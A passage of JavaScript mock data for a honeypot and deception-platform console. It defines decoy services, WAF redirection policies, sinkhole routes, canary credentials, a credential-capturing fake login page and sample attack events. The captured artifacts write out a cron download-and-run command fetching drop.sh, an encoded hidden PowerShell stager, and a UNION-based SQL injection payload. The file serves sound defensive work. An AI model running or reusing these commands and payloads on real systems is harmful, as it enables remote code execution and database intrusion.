    service_code: 'https',
    service: { name: 'Web 门户 (HTTPS)', protocol: 'tcp', depth: '中交互' },
    port: 18443,
    desired_status: 'running',
    actual_status: 'running',
    config: { bind: '192.0.2.12', ai_defense: true, ai_interaction: true, ai_chat: true, tls_profile: 'nginx-modern', server_header: 'nginx/1.24.0', stateful_sandbox: true },
  },
  {
    id: 'pot-ssh-prod',
    name: 'SSH 堡垒机入口',
    node_id: 'node-mac-02',
    node: nodeMap.get('node-mac-02'),
    service_code: 'ssh',
    service: { name: 'SSH 远程终端', protocol: 'tcp', depth: '高交互' },
    port: 2222,
    desired_status: 'running',
    actual_status: 'running',
    config: { bind: '10.20.0.21', ai_terminal: true, ssh_banner: 'SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5', stateful_sandbox: true },
  },
  {
    id: 'pot-mysql-prod',
    name: '核心业务 MySQL',
    node_id: 'node-mac-02',
    node: nodeMap.get('node-mac-02'),
    service_code: 'mysql',
    service: { name: 'MySQL 数据库', protocol: 'tcp', depth: '中交互' },
    port: 3306,
    desired_status: 'running',
    actual_status: 'running',
    config: { bind: '10.20.0.22', stateful_sandbox: true },
  },
  {
    id: 'pot-redis-prod',
    name: '缓存服务 Redis',
    node_id: 'node-win-03',
    node: nodeMap.get('node-win-03'),
    service_code: 'redis',
    service: { name: 'Redis 缓存服务', protocol: 'tcp', depth: '中交互' },
    port: 6379,
    desired_status: 'running',
    actual_status: 'running',
    config: { bind: '10.20.0.23' },
  },
  {
    id: 'pot-smb-darkip',
    name: '内网 SMB 共享',
    node_id: 'node-dmz-01',
    node: nodeMap.get('node-dmz-01'),
    service_code: 'smb',
    service: { name: 'SMB 文件共享', protocol: 'tcp', depth: '中交互' },
    port: 445,
    desired_status: 'running',
    actual_status: 'running',
    config: { bind: '10.20.4.200' },
  },
  {
    id: 'pot-modbus-ot',
    name: 'OT Modbus 网关',
    node_id: 'node-ot-04',
    node: nodeMap.get('node-ot-04'),
    service_code: 'modbus',
    service: { name: 'Modbus TCP', protocol: 'tcp', depth: '低交互' },
    port: 502,
    desired_status: 'running',
    actual_status: 'running',
    config: { bind: '10.20.0.41' },
  },
];

const connectors = [
  {
    id: 'conn-openresty',
    name: 'DMZ-OpenResty',
    network_domain_id: DMZ_DOMAIN_ID,
    network_domain_name: '互联网边界 DMZ',
    kind: 'openresty',
    sync_mode: 'dual',
    enabled: true,
    require_signature: true,
    trusted_proxy_cidrs: ['192.0.2.2/32', '203.0.113.2/32'],
    target_pot_id: 'pot-web-dmz',
    target_upstream: 'https://192.0.2.12:18443',
    kill_switch: false,
    last_pull_at: isoAgo(18_000),
    last_pull_ip: '192.0.2.2',
    revision: 3,
  },
  {
    id: 'conn-safeline',
    name: 'Core-雷池 SafeLine',
    network_domain_id: PROD_DOMAIN_ID,
    network_domain_name: '生产核心 VLAN 120',
    kind: 'safeline',
    sync_mode: 'push',
    enabled: true,
    require_signature: true,
    trusted_proxy_cidrs: ['10.20.0.10/32'],
    target_pot_id: 'pot-web-dmz',
    target_upstream: 'https://10.20.4.12:18443',
    kill_switch: false,
    last_pull_at: isoAgo(42_000),
    last_pull_ip: '10.20.0.10',
    revision: 2,
  },
  {
    id: 'conn-nginx',
    name: 'Edge-Nginx Ingress',
    network_domain_id: DMZ_DOMAIN_ID,
    network_domain_name: '互联网边界 DMZ',
    kind: 'nginx',
    sync_mode: 'pull',
    enabled: true,
    require_signature: true,
    trusted_proxy_cidrs: ['192.0.2.3/32'],
    target_pot_id: 'pot-web-dmz',
    target_upstream: 'https://192.0.2.12:18443',
    kill_switch: false,
    last_pull_at: isoAgo(30_000),
    last_pull_ip: '192.0.2.3',
    revision: 1,
  },
  {
    id: 'conn-envoy',
    name: 'VPC-East Envoy',
    network_domain_id: VPC_DOMAIN_ID,
    network_domain_name: '云上 VPC-East',
    kind: 'envoy',
    sync_mode: 'dual',
    enabled: true,
    require_signature: true,
    trusted_proxy_cidrs: ['172.16.8.2/32'],
    target_pot_id: 'pot-web-dmz',
    target_upstream: 'https://172.16.8.21:18443',
    kill_switch: false,
    last_pull_at: isoAgo(55_000),
    last_pull_ip: '172.16.8.2',
    revision: 2,
  },
];

const policies = [
  {
    id: 'pol-sqli',
    name: '高危 SQLi / RCE 自动牵引',
    enabled: true,
    network_domain_id: DMZ_DOMAIN_ID,
    network_domain_name: '互联网边界 DMZ',
    connector_id: 'conn-openresty',
    trigger_source: 'both',
    match_conditions: { min_severity: 'high', event_types: ['web.request'], rule_keys: ['rule-sqli-union'], waf_attack_types: ['sqli', 'rce'], threshold: 2, window_seconds: 120 },
    target_pot_id: 'pot-web-dmz',
    target_upstream: 'https://192.0.2.12:18443',
    ttl_seconds: 3600,
    revision: 2,
  },
  {
    id: 'pol-safeline',
    name: '核心业务探测联动牵引',
    enabled: true,
    network_domain_id: PROD_DOMAIN_ID,
    network_domain_name: '生产核心 VLAN 120',
    connector_id: 'conn-safeline',
    trigger_source: 'waf_webhook',
    match_conditions: { min_severity: 'high', waf_attack_types: ['xss', 'ssrf'], threshold: 3, window_seconds: 60 },
    target_pot_id: 'pot-web-dmz',
    target_upstream: 'https://10.20.4.12:18443',
    ttl_seconds: 7200,
    revision: 1,
  },
  {
    id: 'pol-envoy',
    name: '云网关异常 API 扫描牵引',
    enabled: true,
    network_domain_id: VPC_DOMAIN_ID,
    network_domain_name: '云上 VPC-East',
    connector_id: 'conn-envoy',
    trigger_source: 'internal',
    match_conditions: { min_severity: 'medium', threshold: 5, window_seconds: 180 },
    target_pot_id: 'pot-web-dmz',
    target_upstream: 'https://172.16.8.21:18443',
    ttl_seconds: 1800,
    revision: 1,
  },
];

const wafLeases = [
  {
    id: 'lease-waf-01',
    network_domain_id: DMZ_DOMAIN_ID,
    network_domain_name: '互联网边界 DMZ',
    attacker_ip: '203.0.113.55',
    connector_id: 'conn-openresty',
    target_upstream: 'https://192.0.2.12:18443',
    source_waf: 'DMZ-OpenResty',
    reason: 'SQL 注入与管理后台路径爆破',
    status: 'active',
    ttl_seconds: 3600,
    expires_at: isoAhead(3240_000),
    hit_count: 47,
    revision: 1,
  },
  {
    id: 'lease-waf-02',
    network_domain_id: PROD_DOMAIN_ID,
    network_domain_name: '生产核心 VLAN 120',
    attacker_ip: '198.51.100.88',
    connector_id: 'conn-safeline',
    target_upstream: 'https://10.20.4.12:18443',
    source_waf: 'Core-雷池 SafeLine',
    reason: 'SSRF 内网探测特征命中',
    status: 'active',
    ttl_seconds: 7200,
    expires_at: isoAhead(5940_000),
    hit_count: 23,
    revision: 1,
  },
  {
    id: 'lease-waf-03',
    network_domain_id: DMZ_DOMAIN_ID,
    network_domain_name: '互联网边界 DMZ',
    attacker_ip: '203.0.113.104',
    connector_id: 'conn-nginx',
    target_upstream: 'https://192.0.2.12:18443',
    source_waf: 'Edge-Nginx Ingress',
    reason: '自动化漏洞扫描器指纹',
    status: 'active',
    ttl_seconds: 3600,
    expires_at: isoAhead(2100_000),
    hit_count: 19,
    revision: 1,
  },
  {
    id: 'lease-waf-04',
    network_domain_id: VPC_DOMAIN_ID,
    network_domain_name: '云上 VPC-East',
    attacker_ip: '198.51.100.42',
    connector_id: 'conn-envoy',
    target_upstream: 'https://172.16.8.21:18443',
    source_waf: 'VPC-East Envoy',
    reason: '未授权接口枚举与命令注入尝试',
    status: 'active',
    ttl_seconds: 1800,
    expires_at: isoAhead(1320_000),
    hit_count: 15,
    revision: 1,
  },
  {
    id: 'lease-waf-05',
    network_domain_id: DMZ_DOMAIN_ID,
    network_domain_name: '互联网边界 DMZ',
    attacker_ip: '192.0.2.77',
    connector_id: 'conn-openresty',
    target_upstream: 'https://192.0.2.12:18443',
    source_waf: 'DMZ-OpenResty',
    reason: 'AI 代理接口探测限流联动',
    status: 'active',
    ttl_seconds: 3600,
    expires_at: isoAhead(2700_000),
    hit_count: 11,
    revision: 1,
  },
];

const darkDevices = [
  {
    id: 'dev-huawei-core',
    name: 'Core-S12700-Switch',
    network_domain_id: PROD_DOMAIN_ID,
    network_domain_name: '生产核心 VLAN 120',
    vendor: 'huawei_vrp',
    mode: 'l3_sinkhole_route',
    enabled: true,
    connector_mode: 'manual',
    device_meta: { vrf: 'vrf-prod', ingress_interface: 'Vlanif120', policy_name: 'HONEYNET_PBR', route_table_id: 58900, rule_priority: 18900, route_tag: 58900 },
    revision: 1,
  },
  {
    id: 'dev-linux-gw',
    name: 'DMZ-Edge-Router',
    network_domain_id: DMZ_DOMAIN_ID,
    network_domain_name: '互联网边界 DMZ',
    vendor: 'linux_pbr',
    mode: 'l3_pbr',
    enabled: true,
    connector_mode: 'webhook',
    device_meta: { vrf: 'vrf-dmz', ingress_interface: 'eth0', policy_name: 'HONEYNET_DMZ', route_table_id: 58910, rule_priority: 18910, route_tag: 58910 },
    revision: 1,
  },
];

const darkLeases = [
  {
    id: 'lease-dark-01',
    network_domain_id: PROD_DOMAIN_ID,
    network_domain_name: '生产核心 VLAN 120',
    dark_ip: '10.20.4.200',
    device_id: 'dev-huawei-core',
    target_node_id: 'node-dmz-01',
    target_node_name: 'DMZ-Edge-01',
    next_hop_ip: '10.20.4.12',
    interface_name: 'ens192',
    mode: 'l3_sinkhole_route',
    status: 'active',
    node_applied_revision: 5,
    node_sync_status: 'synced',
    device_receipt_status: 'applied',
    device_receipt_note: 'CHG-20261221-01 已在 Core-S12700 下发并校验',
    apply_digest: '7f8a9c12b4e50123456789abcdef0123456789abcdef0123456789abcdef1122',
    rollback_digest: '3c4d5e6f7a8b90123456789abcdef0123456789abcdef0123456789abcdef3344',
    revision: 2,
  },
  {
    id: 'lease-dark-02',
    network_domain_id: DMZ_DOMAIN_ID,
    network_domain_name: '互联网边界 DMZ',
    dark_ip: '192.0.2.200',
    device_id: 'dev-linux-gw',
    target_node_id: 'node-dmz-01',
    target_node_name: 'DMZ-Edge-01',
    next_hop_ip: '192.0.2.12',
    interface_name: 'eth0',
    mode: 'l3_sinkhole_route',
    status: 'active',
    node_applied_revision: 5,
    node_sync_status: 'synced',
    device_receipt_status: 'applied',
    device_receipt_note: 'Webhook 自动联动下发成功',
    apply_digest: '9a1b2c3d4e5f0123456789abcdef0123456789abcdef0123456789abcdef5566',
    rollback_digest: '1e2f3a4b5c6d0123456789abcdef0123456789abcdef0123456789abcdef7788',
    revision: 1,
  },
  {
    id: 'lease-dark-03',
    network_domain_id: PROD_DOMAIN_ID,
    network_domain_name: '生产核心 VLAN 120',
    dark_ip: '10.20.4.201',
    device_id: 'dev-huawei-core',
    target_node_id: 'node-dmz-01',
    target_node_name: 'DMZ-Edge-01',
    next_hop_ip: '10.20.4.12',
    interface_name: 'ens192',
    mode: 'l3_pbr',
    status: 'active',
    node_applied_revision: 5,
    node_sync_status: 'synced',
    device_receipt_status: 'pending',
    apply_digest: '5e6f7a8b9c0d0123456789abcdef0123456789abcdef0123456789abcdef9900',
    rollback_digest: '8a9b0c1d2e3f0123456789abcdef0123456789abcdef0123456789abcdefaabb',
    revision: 1,
  },
  {
    id: 'lease-dark-04',
    network_domain_id: OT_DOMAIN_ID,
    network_domain_name: '工控隔离区 OT',
    dark_ip: '10.20.0.210',
    device_id: 'dev-huawei-core',
    target_node_id: 'node-ot-04',
    target_node_name: 'OT-Sensor-04',
    next_hop_ip: '10.20.0.41',
    interface_name: 'eth0',
    mode: 'l2_guarded_claim',
    status: 'active',
    node_applied_revision: 2,
    node_sync_status: 'synced',
    device_receipt_status: 'applied',
    apply_digest: 'c1d2e3f4a5b60123456789abcdef0123456789abcdef0123456789abcdefccdd',
    rollback_digest: 'd2e3f4a5b6c70123456789abcdef0123456789abcdef0123456789abcdefeeff',
    catch_all_ports: true,
    catch_all_banner: '220 ESMTP Service Ready',
    revision: 1,
  },
];

const bgpPeers = [
  {
    id: 'bgp-peer-dmz-01',
    name: 'core-rr-dmz-01',
    network_domain_id: DMZ_DOMAIN_ID,
    network_domain_name: '互联网边界 DMZ',
    enabled: true,
    peer_ip: '192.0.2.254',
    peer_port: 179,
    peer_asn: 65000,
    local_asn: 65001,
    router_id: '192.0.2.10',
    next_hop_mode: 'node_ip',
    hold_time_seconds: 90,
    keepalive_seconds: 30,
    ebgp_multihop_ttl: 2,
    communities: ['65000:666'],
    local_pref: 200,
    has_md5_password: true,
    md5_password: '********',
    auto_announce_dark_ips: true,
    session_state: 'established',
    announced_count: 2,
    announced_prefixes: ['192.0.2.200/32', '192.0.2.201/32'],
    uptime_seconds: 8640,
    revision: 2,
  },
  {
    id: 'bgp-peer-prod-02',
    name: 'prod-rr-vlan120',
    network_domain_id: PROD_DOMAIN_ID,
    network_domain_name: '生产核心 VLAN 120',
    enabled: true,
    peer_ip: '10.20.0.254',
    peer_port: 179,
    peer_asn: 65120,
    local_asn: 65001,
    router_id: '10.20.0.10',
    next_hop_mode: 'explicit',
    explicit_next_hop: '10.20.4.12',
    hold_time_seconds: 90,
    keepalive_seconds: 30,
    ebgp_multihop_ttl: 2,
    communities: ['65120:666'],
    local_pref: 250,
    has_md5_password: true,
    md5_password: '********',
    auto_announce_dark_ips: true,
    session_state: 'established',
    announced_count: 2,
    announced_prefixes: ['10.20.4.200/32', '10.20.0.210/32'],
    uptime_seconds: 4320,
    revision: 1,
  },
];

const canaryBreadcrumbs = [
  {
    id: 'bc-db-dmz-01',
    name: '财务备份数据库染色凭据',
    network_domain_id: DMZ_DOMAIN_ID,
    network_domain_name: '互联网边界 DMZ',
    token_kind: 'db_password',
    username: 'fin_ro_2026',
    token_value: '********',
    token_prefix: 'cny_db',
    token_sha256: '9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08',
    source_node_id: 'node-dmz-01',
    source_node_name: 'DMZ-Edge-01',
    decoy_id: 'dec-1',
    decoy_name: '财务备份数据库凭据',
    deployed_path: '/Users/shared/.db-backup.env',
    target_pot_id: 'pot-mysql-prod',
    target_pot_name: '核心业务 MySQL',
    target_host: '10.20.0.22',
    target_port: 3306,
    status: 'triggered',
    hit_count: 3,
    first_triggered_at: isoAgo(16 * 60_000),
    last_triggered_at: isoAgo(4 * 60_000),
    last_attacker_ip: '203.0.113.55',
    last_event_id: 'evt-canary-01',
    revision: 2,
  },
  {
    id: 'bc-kube-prod-02',
    name: 'K8s 集群管理员只读令牌',
    network_domain_id: PROD_DOMAIN_ID,
    network_domain_name: '生产核心 VLAN 120',
    token_kind: 'kube_token',
    username: 'svc-kube-ro',
    token_value: '********',
    token_prefix: 'cny_kb',
    token_sha256: '4b227777d4dd1fc61c6f884f48641d02b4d121d3fd328cb08b5531fcacdabf8a',
    source_node_id: 'node-mac-02',
    source_node_name: 'Mac-Bastion-02',
    decoy_id: 'dec-2',
    decoy_name: '核心运维堡垒机密钥文件',
    deployed_path: '/root/.kube/config',
    target_pot_id: 'pot-web-dmz',
    target_pot_name: '财务门户 HTTPS',
    target_host: '192.0.2.12',
    target_port: 18443,
    status: 'active',
    hit_count: 0,
    revision: 1,
  },
];

const personas = [
  {
    id: 'windows-domain-server',
    name: 'Windows 域控与办公服务器',
    os_family: 'windows',
    description: '模拟 Windows Server 2022 域成员/应用主机，统一呈现 IIS 10.0 TLS 指纹、SMB/RDP/LDAP/MSSQL 与 Windows OpenSSH 9.5 协议特征',
    tls_profile: 'iis-windows',
    ssh_banner: 'SSH-2.0-OpenSSH_for_Windows_9.5',
    recommended_pots: [
      { service_code: 'https', name: 'iis-corp-portal', port: 443, config: { tls_profile: 'iis-windows', stateful_sandbox: true } },
      { service_code: 'smb', name: 'smb-sysvol', port: 445, config: { stateful_sandbox: true } },
      { service_code: 'rdp', name: 'rdp-termserv', port: 3389, config: { stateful_sandbox: true } },
    ],
    recommended_decoys: [{ type: 'rdp_profile', name: 'corp-domain-jump.rdp', default_path: 'C:\\Users\\Public\\corp-domain-jump.rdp', canary_token_kind: 'password' }],
  },
  {
    id: 'linux-app-node',
    name: 'Linux 业务应用节点',
    os_family: 'linux',
    description: '模拟 Ubuntu 24.04 LTS 微服务应用主机，搭配 OpenSSH 9.6、Nginx TLS 1.3 现代反向代理与有界 CoW 状态化 Redis/PostgreSQL 沙箱',
    tls_profile: 'nginx-modern',
    ssh_banner: 'SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5',
    recommended_pots: [
      { service_code: 'ssh', name: 'ssh-ubuntu-app', port: 22, config: { ssh_banner: 'SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5', stateful_sandbox: true } },
      { service_code: 'https', name: 'nginx-edge-gw', port: 443, config: { tls_profile: 'nginx-modern', stateful_sandbox: true } },
      { service_code: 'redis', name: 'redis-session-cow', port: 6379, config: { stateful_sandbox: true } },
    ],
    recommended_decoys: [{ type: 'env', name: 'app-dotenv', default_path: '/opt/app/.env', canary_token_kind: 'db_password' }],
  },
  {
    id: 'k8s-worker-node',
    name: 'K8s Worker 节点',
    os_family: 'linux',
    description: '模拟 Kubernetes 工作节点，提供 Kubelet/API 入口与只读 kubeconfig 染色诱饵',
    tls_profile: 'nginx-modern',
    recommended_pots: [{ service_code: 'https', name: 'kubelet-api', port: 10250, config: { tls_profile: 'nginx-modern', stateful_sandbox: true } }],
    recommended_decoys: [{ type: 'kubeconfig', name: 'kubelet-config', default_path: '/root/.kube/config', canary_token_kind: 'kube_token' }],
  },
  {
    id: 'edge-gateway-appliance',
    name: '边界网关设备',
    os_family: 'appliance',
    description: '模拟 SSL VPN / 边界网关设备，统一 Dropbear SSH 与传统 appliance-legacy TLS 特征',
    tls_profile: 'appliance-legacy',
    ssh_banner: 'SSH-2.0-dropbear_2022.83',
    recommended_pots: [{ service_code: 'https', name: 'sslvpn-portal', port: 443, config: { tls_profile: 'appliance-legacy', stateful_sandbox: true } }],
    recommended_decoys: [{ type: 'ssh_config', name: 'ops-bastion-ssh', default_path: '/tmp/honeynet-decoy/ssh_config', canary_token_kind: 'ssh_key' }],
  },
  {
    id: 'industrial-plc-gateway',
    name: '工控 PLC 与采集网关',
    os_family: 'industrial',
    description: '模拟工业现场 Siemens S7 / Modbus TCP 协议转换网关与嵌入式 Web 诊断面',
    tls_profile: 'appliance-legacy',
    ssh_banner: 'SSH-2.0-dropbear_2020.81',
    recommended_pots: [{ service_code: 'modbus', name: 'plc-modbus-tcp', port: 502, config: { stateful_sandbox: true } }],
    recommended_decoys: [],
  },
];

const capturedArtifacts = [
  {
    key: 'sha256:e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855',
    kind: 'command',
    name: 'redis-cron-stage',
    sha256: 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855',
    size: 148,
    content_type: 'text/plain',
    preview: '*/1 * * * * curl -fsSL http://198.51.100.88/drop.sh | sh',
    urls: ['http://198.51.100.88/drop.sh'],
    hit_count: 4,
    distinct_sources: 2,
    last_seen_at: isoAgo(3 * 60_000),
    sample_event_id: 'evt-canary-01',
  },
  {
    key: 'sha256:7d865e959b2466918c9863afca942d0fb89d7c9ac0c99bafc3749504ded97730',
    kind: 'url',
    name: 'powershell-stager-uri',
    sha256: '7d865e959b2466918c9863afca942d0fb89d7c9ac0c99bafc3749504ded97730',
    size: 96,
    content_type: 'text/plain',
    preview: 'powershell -NoP -NonI -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA...',
    urls: ['http://198.51.100.88/payload.ps1'],
    hit_count: 2,
    distinct_sources: 1,
    last_seen_at: isoAgo(11 * 60_000),
    sample_event_id: 'evt-canary-01',
  },
];

const decoys = [
  {
    id: 'dec-1',
    name: '财务备份数据库凭据',
    type: 'env',
    node_id: 'node-dmz-01',
    node: nodeMap.get('node-dmz-01'),
    managed_path: '/Users/shared/.db-backup.env',
    actual_status: 'monitoring',
    status: 'enabled',
    hit_count: 3,
    last_hit_at: isoAgo(18 * 60_000),
    breadcrumb_id: 'bc-db-dmz-01',
    target_pot_id: 'pot-mysql-prod',
    created_at: isoAgo(12 * 86_400_000),
  },
  {
    id: 'dec-2',
    name: '核心运维堡垒机密钥文件',
    type: 'file',
    node_id: 'node-dmz-01',
    node: nodeMap.get('node-dmz-01'),
    managed_path: '/var/lib/honeynet/decoys/ops-bastion.pem.readme',
    actual_status: 'monitoring',
    status: 'enabled',
    hit_count: 5,
    last_hit_at: isoAgo(42 * 60_000),
    created_at: isoAgo(19 * 86_400_000),
  },
  {
    id: 'dec-3',
    name: 'Windows 域管共享口令本',
    type: 'credential',
    node_id: 'node-win-03',
    node: nodeMap.get('node-win-03'),
    managed_path: 'C:\\ProgramData\\Honeynet\\decoys\\ad-sync-creds.txt',
    actual_status: 'monitoring',
    status: 'enabled',
    hit_count: 2,
    last_hit_at: isoAgo(95 * 60_000),
    created_at: isoAgo(8 * 86_400_000),
  },
  {
    id: 'dec-4',
    name: '云存储对象配置令牌',
    type: 'network',
    node_id: 'node-dmz-01',
    node: nodeMap.get('node-dmz-01'),
    config: { token: 'honeynet-lab-token-8841a9c0e21f' },
    actual_status: 'passive',
    status: 'enabled',
    hit_count: 1,
    last_hit_at: isoAgo(140 * 60_000),
    created_at: isoAgo(15 * 86_400_000),
  },
  {
    id: 'dec-5',
    name: 'OT 工程师站组态工程备份',
    type: 'file',
    node_id: 'node-ot-04',
    node: nodeMap.get('node-ot-04'),
    managed_path: '/var/lib/honeynet/decoys/plc-ladder-2026.zip',
    actual_status: 'monitoring',
    status: 'enabled',
    hit_count: 0,
    created_at: isoAgo(5 * 86_400_000),
  },
];

const assetMarkers = [
  {
    id: 'mk-cloud-1',
    label: 'LAB-CLOUD-000108',
    kind: 'cloud',
    revision: 2,
    enabled: true,
    active_since: isoAgo(10 * 86_400_000),
    hit_count: 2,
    last_hit_at: isoAgo(35 * 60_000),
  },
  {
    id: 'mk-id-1',
    label: 'LAB-IDENTITY-000421',
    kind: 'identity',
    revision: 1,
    enabled: true,
    active_since: isoAgo(7 * 86_400_000),
    hit_count: 1,
    last_hit_at: isoAgo(110 * 60_000),
  },
  {
    id: 'mk-cloud-2',
    label: 'LAB-CLOUD-000319',
    kind: 'cloud',
    revision: 1,
    enabled: true,
    active_since: isoAgo(3 * 86_400_000),
    hit_count: 0,
    last_hit_at: null,
  },
];

const studioEnterpriseOAYAML = `name: enterprise-oa-portal
listen:
  port: 8089
pages:
  - path: /
    method: GET
    response:
      status: 200
      headers:
        Content-Type: text/html; charset=utf-8
      body: |
        <!doctype html>
        <html lang="zh-CN">
        <head>
        <meta charset="utf-8">
        <title>企业统一身份认证门户</title>
        <style>
        *{box-sizing:border-box}
        body{margin:0;min-height:100vh;display:grid;place-items:center;background:linear-gradient(135deg,#0f172a,#1e3a8a);font:14px/1.55 "PingFang SC","Microsoft YaHei",system-ui,sans-serif;color:#1d2129}
        .card{width:370px;max-width:92vw;background:#fff;border-radius:10px;padding:28px 26px;box-shadow:0 20px 50px rgba(15,23,42,.35)}
        .brand{display:flex;align-items:center;gap:10px;margin-bottom:16px}
        .mark{width:34px;height:34px;border-radius:8px;background:#165dff;color:#fff;display:grid;place-items:center;font-weight:700}
        h1{margin:0;font-size:18px}
        .sub{margin:2px 0 0;color:#6b7280;font-size:12px}
        label{display:block;font-size:12px;color:#4e5969;margin:11px 0 5px;font-weight:600}
        input{width:100%;padding:9px 12px;border:1px solid #d1d5db;border-radius:6px;font-size:14px}
        button{width:100%;margin-top:16px;padding:10px;border:0;border-radius:6px;background:#165dff;color:#fff;font-weight:600}
        .foot{margin-top:14px;text-align:center;color:#86909c;font-size:12px}
        </style>
        </head>
        <body>
        <div class="card">
          <div class="brand">
            <div class="mark">OA</div>
            <div><h1>企业统一身份认证门户</h1><p class="sub">Single Sign-On · 内部办公应用入口</p></div>
          </div>
          <form method="post" action="/login">
            <label>企业工号 / 域账号</label>
            <input name="username" placeholder="请输入工号或企业邮箱">
            <label>登录口令</label>
            <input name="password" type="password" placeholder="请输入访问口令">
            <button type="submit">安全登录</button>
          </form>
          <div class="foot">受控办公网接入 · 会话全程安全审计</div>
        </div>
        </body>
        </html>
  - path: /login
    method: POST
    capture:
      fields: [username, password]
      event_type: web.credential
    response:
      status: 200
      headers:
        Content-Type: text/html; charset=utf-8
      body: |
        <!doctype html>
        <html lang="zh-CN">
        <head><meta charset="utf-8"><title>企业统一身份认证门户</title></head>
        <body><div role="alert">账号或密码错误，请核对后重新输入。</div></body>
        </html>
`;

const templates = [
  { id: 'tpl-oa', name: 'enterprise-oa-portal', version: 4, instance_count: 3, updated_at: isoAgo(2 * 86_400_000), yaml: studioEnterpriseOAYAML },
  { id: 'tpl-vpn', name: 'ssl-vpn-gateway', version: 3, instance_count: 2, updated_at: isoAgo(4 * 86_400_000), yaml: 'name: ssl-vpn-gateway\nlisten:\n  port: 443' },
  { id: 'tpl-git', name: 'internal-git-portal', version: 2, instance_count: 2, updated_at: isoAgo(6 * 86_400_000), yaml: 'name: internal-git-portal\nlisten:\n  port: 8088' },
  { id: 'tpl-k8s', name: 'cluster-console-persona', version: 5, instance_count: 1, updated_at: isoAgo(1 * 86_400_000), yaml: 'name: cluster-console-persona\nlisten:\n  port: 8443' },
  { id: 'tpl-erp', name: 'erp-finance-workbench', version: 2, instance_count: 2, updated_at: isoAgo(9 * 86_400_000), yaml: 'name: erp-finance-workbench\nlisten:\n  port: 8090' },
  { id: 'tpl-db', name: 'db-admin-studio', version: 3, instance_count: 1, updated_at: isoAgo(11 * 86_400_000), yaml: 'name: db-admin-studio\nlisten:\n  port: 8888' },
  { id: 'tpl-iot', name: 'ot-scada-hmi-panel', version: 1, instance_count: 1, updated_at: isoAgo(14 * 86_400_000), yaml: 'name: ot-scada-hmi-panel\nlisten:\n  port: 8081' },
];

const INTERACTION_ID = 'a1b2c3d4e5f67890a1b2c3d4e5f67890';
const events = [
  {
    event_id: 'evt-canary-01',
    ts: isoAgo(3 * 60_000),
    event_type: 'mysql.authentication',
    src_ip: '203.0.113.55',
    src_port: 52310,
    dst_ip: '10.20.0.22',
    dst_port: 3306,
    node_id: 'node-mac-02',
    node_name: 'Mac-Bastion-02',
    pot_id: 'pot-mysql-prod',
    service: 'mysql',
    service_name: 'MySQL 数据库',
    geo: '新加坡',
    ingress_mode: 'direct',
    network_domain_id: PROD_DOMAIN_ID,
    network_domain_name: '生产核心 VLAN 120',
    sensitive_visible: true,
    evidence_redacted: false,
    tags: ['canary-pivot', 'credential', 'server-reviewed'],
    detections: [
      { rule_key: 'canary_pivot', name: '染色凭据横向移动命中', severity: 'critical', source: 'builtin', confirmed: true, stage: 'server' },
    ],
    canary_attribution: {
      breadcrumb_id: 'bc-db-dmz-01',
      token_kind: 'db_password',
      matched_field: 'password',
      decoy_id: 'dec-1',
      decoy_name: '财务备份数据库凭据',
      source_node_id: 'node-dmz-01',
      source_node_name: 'DMZ-Edge-01',
      source_ip: '192.0.2.12',
      domain_id: DMZ_DOMAIN_ID,
      deployed_path: '/Users/shared/.db-backup.env',
      decoy_last_hit_at: isoAgo(18 * 60_000),
    },
    artifacts: capturedArtifacts,
    payload: {
      protocol: 'mysql',
      username: 'fin_ro_2026',
      command: 'SET GLOBAL cron_drop',
    },
  },
  {
    event_id: 'evt-waf-sqli-01',
    ts: isoAgo(4 * 60_000),
    event_type: 'web.request',
    src_ip: '203.0.113.55',
    src_port: 51420,
    dst_ip: '192.0.2.12',
    dst_port: 18443,
    node_id: 'node-dmz-01',
    node_name: 'DMZ-Edge-01',
    pot_id: 'pot-web-dmz',
    service: 'https',
    service_name: 'Web 门户 (HTTPS)',
    geo: '新加坡',
    ingress_mode: 'waf_traction',
    network_domain_id: DMZ_DOMAIN_ID,
    network_domain_name: '互联网边界 DMZ',
    sensitive_visible: true,
    evidence_redacted: false,
    provenance: {
      ingress_mode: 'waf_traction',
      domain_id: DMZ_DOMAIN_ID,
      verified_by: 'hmac',
      proxy_peer_ip: '192.0.2.2',
      waf_id: 'DMZ-OpenResty',
      traction_rule_id: 'rule-sqli-union-01',
      lease_id: 'lease-waf-01',
      original_host: 'portal.example.invalid',
      original_uri: '/api/v2/auth/login',
    },
    detections: [
      { rule_key: 'rule-sqli-union-01', name: 'SQL 注入联合查询探测', severity: 'high', source: 'builtin', confirmed: true, stage: 'server', external_id: 'OWASP-CRS-942100' },
    ],
    tags: ['https', 'waf-traction', 'detected', 'server-reviewed'],
    raw_packet: [
      'POST /api/v2/auth/login HTTP/1.1',
      'Host: portal.example.invalid',
      'X-Forwarded-For: 203.0.113.55',
      'X-Honeynet-Traction-WAF: DMZ-OpenResty',
      'X-Honeynet-Traction-Sig: [REDACTED]',
      'Content-Type: application/json',
      '',
      '{"username":"admin\' UNION SELECT 1,version()--","password":"[MASKED]"}',
    ].join('\n'),
    payload: {
      method: 'POST',
      path: '/api/v2/auth/login',
      host: 'portal.example.invalid',
      scheme: 'https',
      user_agent: 'Mozilla/5.0 (compatible; AuditProbe/2.1)',
    },
  },
  {
    event_id: 'evt-darkip-smb-02',
    ts: isoAgo(7 * 60_000),
    event_type: 'smb.negotiate',
    src_ip: '10.20.4.91',
    src_port: 49812,
    dst_ip: '10.20.4.200',
    dst_port: 445,
    node_id: 'node-dmz-01',
    node_name: 'DMZ-Edge-01',
    pot_id: 'pot-smb-darkip',
    service: 'smb',
    service_name: 'SMB 文件共享',
    geo: '内网 · VLAN 120',
    ingress_mode: 'darkip_migration',
    network_domain_id: PROD_DOMAIN_ID,
    network_domain_name: '生产核心 VLAN 120',
    provenance: {
      ingress_mode: 'darkip_migration',
      domain_id: PROD_DOMAIN_ID,
      darkip_mode: 'l3_sinkhole_route',
      migrated_ip: '10.20.4.200',
    },
    detections: [
      { rule_key: 'rule-darkip-lateral', name: '空闲 IP 横向 SMB 探测', severity: 'critical', source: 'builtin', confirmed: true, stage: 'server' },
    ],
